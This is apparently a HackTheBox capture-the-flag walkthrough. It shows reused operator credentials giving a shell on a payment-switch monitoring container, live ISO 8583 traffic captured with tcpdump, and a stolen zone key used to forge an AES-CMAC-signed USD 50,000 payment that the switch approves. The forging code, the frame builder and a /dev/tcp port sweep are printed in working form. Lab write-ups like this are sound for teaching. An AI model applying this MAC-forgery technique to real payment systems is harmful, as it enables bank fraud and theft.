---
title: HackTheBox - OpGiltDoctrine-Switchback
description: Walkthrough of the HackTheBox Hard machine OpGiltDoctrine-Switchback - reused operator credentials get a shell on the payment-switch monitoring container, and with a stolen Zone Authentication Key we forge an AES-CMAC-signed ISO 8583 message. The switch approves a fraudulent USD 50,000.00 payment, the risk engine opens a case, and the flag renders in the Ops Console alert body.
date: 2026-12-22
slug: HackTheBox-OpGiltDoctrine-Switchback
teaser: /assets/images/htb-opgiltdoctrine-switchback/teaser.png
categories:
- hackthebox
tags:
- hackthebox
- linux
- hard
- iso-8583
- payment-switch
- aes-cmac
- mac-forgery
- tcpdump
- packet-capture
- credential-reuse
- docker
htb:
  machine: OpGiltDoctrine-Switchback
  os: Linux
  difficulty: Hard
  icon: /assets/images/htb-opgiltdoctrine-switchback/icon.png
---
<!-- TODO before publishing (only after the machine retires):
       - mask the flag in the 05_case_flag.png screenshot
       - set htb.points / htb.profile once confirmed -->
Switchback is a Hard Linux box built around a bank's payment switch. The scenario carries two things over from the earlier Operation Gilt Doctrine boxes: the operator login `operator:bigmoney1`, and a Zone Authentication Key (ZAK) recovered from a compromised HSM. The task is to prove the stolen key alone is enough to make the switch accept a fraudulent instruction - a USD 50,000.00 payment to a Lagos merchant. Reused credentials get a shell on the switch's monitoring container, but from there the flag is unreadable on disk - it only appears when the risk engine sees an *approved* high-value payment. So the whole box comes down to one thing: speak the switch's ISO 8583 dialect, sign a message with the ZAK, and get it to answer "approved". The two subtleties are a MAC serialization detail and the fact that the live card has to be learned from real traffic, not guessed.

# Nmap

```console
┌──(kali㉿kali)-[~/htb/switchback]
└─$ nmap -sC -sV -oN switchback.nmap 10.129.248.197
Nmap scan report for 10.129.248.197
Host is up (0.18s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
2222/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
8080/tcp open  http    Werkzeug/waitress (Flask)
|_http-title: Sign in | Wrenford Acquiring
```

Two SSH daemons stand out: 22 is the Ubuntu 24.04 host, 2222 is a Debian 12 container. Port 8080 is a Flask app behind waitress - the "Wrenford Acquiring" Ops Console.

# Ops Console (8080)

`/` redirects to `/login`. The recovered operator credentials (`operator:bigmoney1`) log straight in through the browser:

![](/assets/images/htb-opgiltdoctrine-switchback/01_login.png)

The session cookie is a plain signed token - `operator|operator|<expiry>|<hmac>`, HMAC over `username|role|expiry`.

The dashboard is a payment-operations console: service health, message volume, open cases. The **Message streams** page shows live payment *decisions* coming off the switch - `0200→0210` financial pairs, `0800→0810` network pairs, with merchant, STAN and amount.

![](/assets/images/htb-opgiltdoctrine-switchback/03_transactions.png)

A `protect_view` cookie set to `1` masks amount/merchant/PAN as "Restricted"; setting it to `0` unmasks everything. The **Alerts** queue is where risk cases land, and a case page is the only place the flag renders - but the queue is empty, so there is nothing to read yet.

# Foothold - the monitoring container

The operator credentials are reused on the container SSH (2222), though not on the host (22):

```console
┌──(kali㉿kali)-[~/htb/switchback]
└─$ ssh -p 2222 operator@10.129.248.197
operator@10.129.248.197's password:

operator@pgw-monitor-01:~$ id
uid=1001(operator) gid=1001(monitorops) groups=1001(monitorops)
operator@pgw-monitor-01:~$ hostname -I
172.19.0.2
```

This is `pgw-monitor-01`, a container on the `172.19.0.0/24` Docker network. A quick sweep finds the gateway/host at `.1`, us at `.2`, and the acquiring switch at `.3`:

```console
operator@pgw-monitor-01:~$ for h in 1 2 3; do
>   for p in 22 5000 5001 8080; do
>     timeout 1 bash -c "echo > /dev/tcp/172.19.0.$h/$p" 2>/dev/null && echo "172.19.0.$h:$p open"
>   done
> done
172.19.0.1:22 open
172.19.0.1:8080 open
172.19.0.2:5000 open
172.19.0.2:8080 open
172.19.0.3:5001 open
```

# Reading the stack

The whole monitoring app sits in `/app` and is world-readable, so we can just read it:

```console
operator@pgw-monitor-01:~$ find /app -name '*.py' | sort
/app/main.py
/app/relay.py
/app/ops/consumer.py
/app/ops/rules.py
/app/ops/config.py
/app/ops/db.py
/app/ops/mti.py
/app/ops/web.py
/app/ops/services/cases.py
/app/ops/services/decisions.py
...
```

`relay.py` is the only way to the switch. It listens on `0.0.0.0:5000`, and before it proxies anything it authenticates *upstream* with a challenge-response using a key we can't read (`/etc/acquiring/relay-auth-key`, `root:pgwsvc`):

```python
def _authenticate_upstream(upstream: socket.socket) -> None:
    upstream.settimeout(5)
    challenge = _recv_exact(upstream, 36)
    if challenge[:4] != AUTH_MAGIC:                       # b"PGW1"
        raise ConnectionError("invalid upstream authentication challenge")
    secret = AUTH_KEY_PATH.read_bytes().strip()
    digest = hmac.digest(secret, challenge[4:], "sha256")
    upstream.sendall(AUTH_MAGIC + digest)
    if _recv_exact(upstream, 1) != b"\x01":
        raise ConnectionError("upstream authentication failed")
```

That handshake is the catch: we can't talk to the switch directly (we don't have the key), but the relay does it for us, so anything we send to `127.0.0.1:5000` reaches the switch already authenticated. The relay only audits frame *metadata* (direction, MTI, length) - never content.

`ops/consumer.py` is what produces the flag. It tails the switch's decision log, runs each decision through the rule engine, and on a match reads `flag.txt` and writes it into a `cases` row:

```python
def process_event(conn, event):
    ...
    rule = first_matching_rule(conn, event)
    if rule is None:
        return
    flag_value = Config.FLAG_PATH.read_text(encoding="utf-8").strip()   # /etc/acquiring/flag.txt
    if not flag_value:
        return
    case_id = f"CASE-{event_id.rsplit('-', 1)[-1].upper()}"
    conn.execute("INSERT OR IGNORE INTO cases(... de39, ... flag_value) VALUES (...)",
                 (..., event.get("de39"), ..., flag_value))
```

The decision is only labelled `Approved` when `de39 == "00"`, and the flag is rendered **only** in the case HTML - no API returns it:

```jinja
{% if case.flag_value %}
<div class="alert alert-danger"><strong>Flag:</strong> <code>{{ case.flag_value }}</code></div>
{% endif %}
```

Everything valuable - `flag.txt`, the monitor DB, the switch-events log - is `pgwsvc`/`root` and sealed off from `operator`. There is no file to read and no privilege to escalate to on this container. The flag only materialises when the consumer sees an **approved** (`de39=00`) decision that trips a risk rule, so the intended path is to make the switch *approve* a high-value payment to `MERCH_LAGOS_777`.

# The switch protocol (ISO 8583)

The switch speaks length-prefixed (2-byte big-endian) **ASCII ISO 8583**: a 4-char MTI, a 16-char hex bitmap, then the data elements. The security field is DE64, a 16-char MAC. Probing confirms the MAC is an AES-CMAC under the ZAK:

```
DE64 = AES-CMAC( bytes.fromhex(ZAK),  MTI + bitmap + all-fields-before-DE64 )[:8]
       16 uppercase hex chars
```

The construction is easy to state and easy to get subtly wrong, because the switch verifies the MAC over the bytes **exactly as they appear on the wire**. Two details:

- The bitmap already has DE64's bit set, so the MAC input ends with bitmap byte `01`. Computing the CMAC *before* adding DE64 signs a bitmap ending `00`, and verification fails.
- The bitmap is **lowercase** hex. The switch canonicalises it to lowercase before verifying, so an uppercase bitmap (`...C08201`) is rejected even though every field value is identical. The MAC value itself stays uppercase.

Get either wrong and the switch replies `0210` with **DE39 = 63** ("security violation") - a MAC-level rejection. A clean forge with the right key but the wrong card returns **DE39 = 57** ("transaction not permitted") instead, which is the clue that the key is fine and the *card* is the problem.

A small builder covers the whole dialect - a field table, the bitmap, and the CMAC:

```python
from datetime import datetime, timezone
from cryptography.hazmat.primitives.ciphers import algorithms
from cryptography.hazmat.primitives.cmac import CMAC

ZAK = bytes.fromhex("043092A6B091DB099AA434F7C3A8CA35")

# de -> (len, llvar digits);  0 = fixed width
SPEC = {2:(19,2), 3:(6,0), 4:(12,0), 7:(10,0), 11:(6,0), 12:(6,0), 13:(4,0),
        18:(4,0), 22:(3,0), 24:(3,0), 37:(12,0), 41:(8,0), 42:(15,0),
        49:(3,0), 55:(999,3), 64:(16,0)}

def bitmap(des):
    bits = ["0"] * 64
    for d in des:
        bits[d - 1] = "1"
    return f"{int(''.join(bits), 2):016x}"        # lowercase - the switch is picky

def encode(mti, f):
    out = mti + bitmap(sorted(int(k) for k in f))
    for d in sorted(int(k) for k in f):
        n, v = SPEC[d]
        s = str(f[d])[:n]
        out += (f"{len(s):0{v}d}" if v else "") + s
    return out.encode()

def mac(body):
    c = CMAC(algorithms.AES(ZAK))
    c.update(body)
    return c.finalize()[:8].hex().upper()

def parse(frame):
    body = frame[2:]
    bits = f"{int(body[4:20].decode(), 16):064b}"
    pos, f = 20, {}
    for d in [i + 1 for i, b in enumerate(bits) if b == "1"]:
        n, v = SPEC[d]
        if v:
            ln = int(body[pos:pos + v]); pos += v
        else:
            ln = n
        f[d] = body[pos:pos + ln].decode(); pos += ln
    return f
```

# Capturing live traffic

The MAC rule tells us how to sign a frame; it does not tell us which card and terminal are currently valid. That profile is reseeded on every machine instance, so nothing can be hardcoded - the live card has to be read off the wire. The synopsis hints at exactly this: *capture ISO 8583 messages between the gateway and the acquiring switch*.

`operator` can't open raw sockets, but `tcpdump` carries file capabilities:

```console
operator@pgw-monitor-01:~$ getcap "$(command -v tcpdump)"
/usr/bin/tcpdump cap_net_admin,cap_net_raw=eip
operator@pgw-monitor-01:~$ timeout 45 tcpdump -i any -s0 -w /tmp/cap.pcap 'tcp port 5000 or tcp port 5001'
45 packets captured
```

Sending frames from inside the container is a few lines - one connection per frame, read the length-prefixed reply back. This lives at `/tmp/relay_send.py`:

```python
import binascii, socket, sys

RELAY = ("127.0.0.1", 5000)

def send(frame, wait=4.0):
    s = socket.create_connection(RELAY, timeout=10)
    s.settimeout(wait)
    out = b""
    try:
        s.sendall(frame)
        while True:
            try:
                chunk = s.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk
            if len(out) >= 2 and len(out) >= 2 + int.from_bytes(out[:2], "big"):
                break    # got the whole length-prefixed frame
        return out
    finally:
        s.close()

def dump(tag, data):
    print(f"[{tag}] {len(data)} bytes")
    print("  hex : " + data.hex())
    print("  ascii: " + "".join(chr(b) if 32 <= b < 127 else "." for b in data))

if __name__ == "__main__":
    args = sys.argv[1:]
    wait = 4.0
    if args and args[0] == "--wait":
        wait, args = float(args[1]), args[2:]
    for arg in args:
        frame = binascii.unhexlify(arg)
        dump("req", frame)
        dump("resp", send(frame, wait))
```

The legit gateway submits a transaction every 10-15 seconds and the relay pipes the bytes through unchanged, so the capture contains real, approved, MAC'd `0200`s. Pulling the pcap back and reading the ASCII frames gives a complete, known-good template:

```console
┌──(kali㉿kali)-[~/htb/switchback]
└─$ python3 payloads/iso.py parse <captured-0200-hex>
MTI    : 0200
DE2  : '5060990000001044'      # PAN - this instance's live card
DE3  : '000000'                # purchase
DE4  : '000000012000'          # USD 120.00
DE7  : '1222094602'
DE11 : '000019'                # STAN
DE18 : '5411'  DE22 : '051'  DE24 : '206'
DE37 : '000000191222'          # RRN
DE41 : 'BR004033'              # terminal
DE42 : 'MERCH_KAN_033  '       # merchant (15, space-padded)
DE49 : '840'                   # USD
DE55 : 'DF01...DE7A85'         # EMV data
DE64 : '09FCC71194B0A010'      # MAC
```

Two offline checks lock the plan down before anything is sent. First, our CMAC over the captured frame (body excluding the MAC field) reproduces its DE64 exactly - so the construction and the key are right for this instance. Second, an exact byte-for-byte replay of the captured frame comes back with **DE39 = 68** ("transaction too late"): the MAC is *accepted*, the frame is merely stale. That proves the MAC path works and tells us any later `63` is our own serialization, not the key.

# Forging the payment

Take the real approved `0200` as a template: keep this instance's live PAN, terminal and EMV blob, refresh the timing fields so the frame isn't stale, and swap in the fraud amount and merchant. Re-sign with the ZAK - lowercase bitmap, DE64 bit set - and send it through the relay from the container. That is just the builder from before, driven off a captured frame:

```python
def forge(real_hex, amount, merchant):
    f = parse(bytes.fromhex(real_hex))            # fields from a captured approved 0200
    now = datetime.now(timezone.utc)
    stan = now.strftime("%H%M%S")
    f[4], f[42] = amount, merchant                # swap in the fraud amount + merchant
    f[7]  = now.strftime("%m%d%H%M%S")
    f[11] = f[12] = stan
    f[13] = now.strftime("%m%d")
    f[37] = ("0000" + stan + now.strftime("%m%d"))[:12]
    f[64] = "0" * 16                              # reserve DE64 so the bitmap carries the bit
    body = encode("0200", f)[:-16]                # mti + bitmap(bit 64) + fields, no mac yet
    f[64] = mac(body)
    frame = encode("0200", f)
    return len(frame).to_bytes(2, "big") + frame

frame = forge(real, "000005000000", "MERCH_LAGOS_777")   # USD 50,000.00
print(frame.hex())
```

Run it, copy the frame hex into `relay_send.py` on the container, and read the reply:

```console
┌──(kali㉿kali)-[~/htb/switchback]
└─$ python3 payloads/forge_from_real.py --real <captured-0200-hex>
forged 0200 : 02007238450008c08201165060990000001044000000000005000000...BR004033MERCH_LAGOS_777840038DF01...DE7A85D77F6D8B959F865E
DE64 MAC    : D77F6D8B959F865E
send it from the SSH session on pgw-monitor-01:
    python3 /tmp/relay_send.py --wait 6 00bb303230...
```

```console
operator@pgw-monitor-01:~$ python3 /tmp/relay_send.py --wait 6 00bb303230...
[resp] 122 bytes
  ascii: .x0210323800000ac08001...00BR004033MERCH_LAGOS_777840CC272DF90...
```

The reply parses to **DE39 = 00** - approved - for USD 50,000.00 to `MERCH_LAGOS_777`, and the switch signs its `0210` with a MAC we can reproduce exactly. The switch has accepted a fraudulent instruction on the strength of the stolen key alone.

Within seconds the risk engine picks up the approved decision and opens a case. On the dashboard, the forged payment now sits at the top of the alert queue:

![](/assets/images/htb-opgiltdoctrine-switchback/06_dashboard_hit.png)

# The flag

Opening the case (with `protect_view=0` to unmask) shows the approved USD 50,000.00 payment to `MERCH_LAGOS_777`, flagged `MERCHANT_AMOUNT_ANOMALY`, with the flag rendered in the alert body:

![](/assets/images/htb-opgiltdoctrine-switchback/05_case_flag.png)

The answer to the scenario is yes: the Zone Authentication Key alone is sufficient. The switch's only cryptographic check on an incoming instruction is the AES-CMAC in DE64, and with the key plus the correct serialization a USD 50,000.00 payment to an arbitrary merchant is accepted as legitimate.

# Recap

- Two SSH daemons and a Flask Ops Console; `operator:bigmoney1` (reused) logs into both the console and the container on 2222.
- The monitoring container can reach the acquiring switch only through a relay that performs the upstream HMAC auth for us.
- The flag is unreadable on disk and only appears when the risk engine sees an **approved** high-value payment, so the box is about making the switch say "approved".
- The switch's ISO 8583 messages are MAC'd with AES-CMAC under the stolen ZAK; the MAC must cover a lowercase bitmap with the DE64 bit already set, or it returns `63`.
- The live card/terminal is reseeded per instance, so it has to be captured from gateway traffic with `tcpdump` (which carries `cap_net_raw`) rather than hardcoded.
- Forging a `0200` for USD 50,000.00 to `MERCH_LAGOS_777` from a captured template returns `DE39 = 00`; the risk engine opens a `MERCHANT_AMOUNT_ANOMALY` case and the flag renders in its alert body.
